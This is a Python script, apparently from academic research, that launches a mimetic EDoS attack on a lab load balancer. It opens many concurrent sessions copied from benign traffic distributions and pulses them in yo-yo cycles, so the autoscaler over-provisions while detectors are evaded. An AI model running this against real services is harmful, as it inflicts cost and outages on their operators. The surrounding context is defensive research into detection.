#!/usr/bin/env python3
# Copyright (C) 2022 Alexandre Mitsuru Kaihara
#
#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.
#
#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.
#
#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <http://www.gnu.org/licenses/>.

# Brief: atacante EDoS MIMETICO (exploratorio; trabalho futuro do artigo).
# Roda DENTRO de um container atacante (uma origem = um IP). Em vez do
# slowhttptest, mantem --conns sessoes concorrentes que reusam SEM ALTERACAO o
# gerador benigno estilo SURGE (client_profiles.py): tamanhos de requisicao,
# intervalos entre requisicoes e think-times saem das MESMAS distribuicoes da
# frota legitima. O ataque vira puramente volumetrico: muitas sessoes com cara
# de usuario, espalhadas por muitas origens.
#
# Por que essa mimica e defensavel: nao inventamos uma distribuicao "parecida".
# O trafego do ataque E a distribuicao benigna (think-scale = 1). Um detector
# que o separe so pode estar usando volume ou concentracao, nao a forma.
#
# Alavanca: o LB conta toda conexao TCP ESTABELECIDA durante a vida inteira
# dela (loadbalancer/lb.py, handle()) e o autoescalador escala por essa conta.
# Uma sessao benigna so segura conexao enquanto esta ativa (+ KeepAliveTimeout
# do Apache, 5 s); no think-time longo a conexao fecha. --think-scale < 1
# comprime os think-times: a sessao segura conexao por mais tempo (mais carga
# por origem) e se afasta da distribuicao benigna (mais detectavel). Esse e o
# eixo do compromisso dano x furtividade que a varredura mede.
#
# Uso:
#   mimic_attacker.py --target 192.168.100.10 --port 80 --conns 2 \
#       --profile mixed --think-scale 1.0 --mode yoyo \
#       --pulse-on 720 --pulse-off 1620 --seed 1 --origin-id 3
#
# Eventos: mesmo formato do edos_attacker.py em /home/attack_events.csv
# (epoch,iso,attacker,event,detail), para a analise usar as fases reais.

import argparse
import csv
import datetime
import os
import signal
import socket
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import client_profiles as cp  # noqa: E402  (copiado para /home ao lado deste)

EVENTS_CSV = '/home/attack_events.csv'
EVENTS_HEADER = ['epoch', 'iso', 'attacker', 'event', 'detail']
ATTACKER_NAME = socket.gethostname()


def _iso(epoch):
    return datetime.datetime.fromtimestamp(epoch).astimezone().isoformat(
        timespec='milliseconds')


def log_event(event, detail=''):
    now = time.time()
    try:
        new = not os.path.exists(EVENTS_CSV) or os.path.getsize(EVENTS_CSV) == 0
        with open(EVENTS_CSV, 'a', newline='') as f:
            w = csv.writer(f)
            if new:
                w.writerow(EVENTS_HEADER)
            w.writerow([f"{now:.3f}", _iso(now), ATTACKER_NAME, event, detail])
    except OSError:
        pass
    sys.stderr.write(f"[mimetico] {_iso(now)} {event} {detail}\n".rstrip() + "\n")
    sys.stderr.flush()


class ScaledThink:
    """Envolve um perfil benigno e multiplica TODOS os think-times (intra e
    entre sessoes) por `scale`. scale=1 deixa o perfil identico ao benigno."""

    def __init__(self, profile, scale):
        self._p = profile
        self._scale = scale
        orig_build = profile.build_session
        orig_idle = profile.idle_after_session

        def build():
            reqs = orig_build()
            for r in reqs:
                r.think_after *= scale
            return reqs

        profile.build_session = build
        profile.idle_after_session = lambda: orig_idle() * scale

    def run(self):
        self._p.run()


def run_pulse(args, duration, cycle):
    # --conns sessoes em paralelo, cada uma com client_id proprio e
    # deterministico (origem, indice da sessao, ciclo), todas ate o fim do pulso.
    threads = []
    for k in range(args.conns):
        cid = args.origin_id * 1000 + k + cycle * 100000
        cfg = cp.ClientConfig(target_vip=args.target, target_port=args.port,
                              seed=args.seed, client_id=cid, duration=duration)
        prof = ScaledThink(cp.build_profile(args.profile, cfg), args.think_scale)
        t = threading.Thread(target=prof.run, daemon=True)
        t.start()
        threads.append(t)
        # Espalha a partida das sessoes no primeiro segundo, como usuarios que
        # chegam juntos mas nao no mesmo milissegundo.
        time.sleep(min(1.0 / max(args.conns, 1), 0.2))
    for t in threads:
        t.join(timeout=duration + 30)


def main():
    p = argparse.ArgumentParser()
    p.add_argument('--target', required=True)
    p.add_argument('--port', type=int, default=80)
    p.add_argument('--conns', type=int, default=2,
                   help='sessoes concorrentes nesta origem')
    p.add_argument('--profile', default='mixed', choices=sorted(cp.PROFILES))
    p.add_argument('--think-scale', type=float, default=1.0,
                   help='1 = identico ao benigno; <1 comprime os think-times')
    p.add_argument('--mode', default='yoyo', choices=['yoyo', 'sustained'])
    p.add_argument('--pulse-on', type=int, default=720)
    p.add_argument('--pulse-off', type=int, default=1620)
    p.add_argument('--duration', type=int, default=0)
    p.add_argument('--seed', type=int, default=0)
    p.add_argument('--origin-id', type=int, default=1)
    p.add_argument('--name', default=None)
    args = p.parse_args()

    global ATTACKER_NAME
    if args.name:
        ATTACKER_NAME = args.name

    def _on_sigterm(*_):
        log_event('stop', 'reason=sigterm')
        sys.exit(0)
    signal.signal(signal.SIGTERM, _on_sigterm)

    log_event('start', f"mode={args.mode} test=mimic conns={args.conns} "
                       f"profile={args.profile} think_scale={args.think_scale} "
                       f"pulse_on={args.pulse_on} pulse_off={args.pulse_off} "
                       f"duration={args.duration}")
    if args.mode == 'sustained':
        total = args.duration if args.duration > 0 else 86400
        log_event('pulse_on', 'sustained')
        run_pulse(args, total, 0)
        log_event('pulse_off', 'sustained')
        log_event('stop', 'reason=duration_elapsed')
        return
    cycle = 0
    while True:
        cycle += 1
        log_event('pulse_on', f"cycle={cycle}")
        run_pulse(args, args.pulse_on, cycle)
        log_event('pulse_off', f"cycle={cycle}")
        time.sleep(args.pulse_off)


if __name__ == '__main__':
    main()
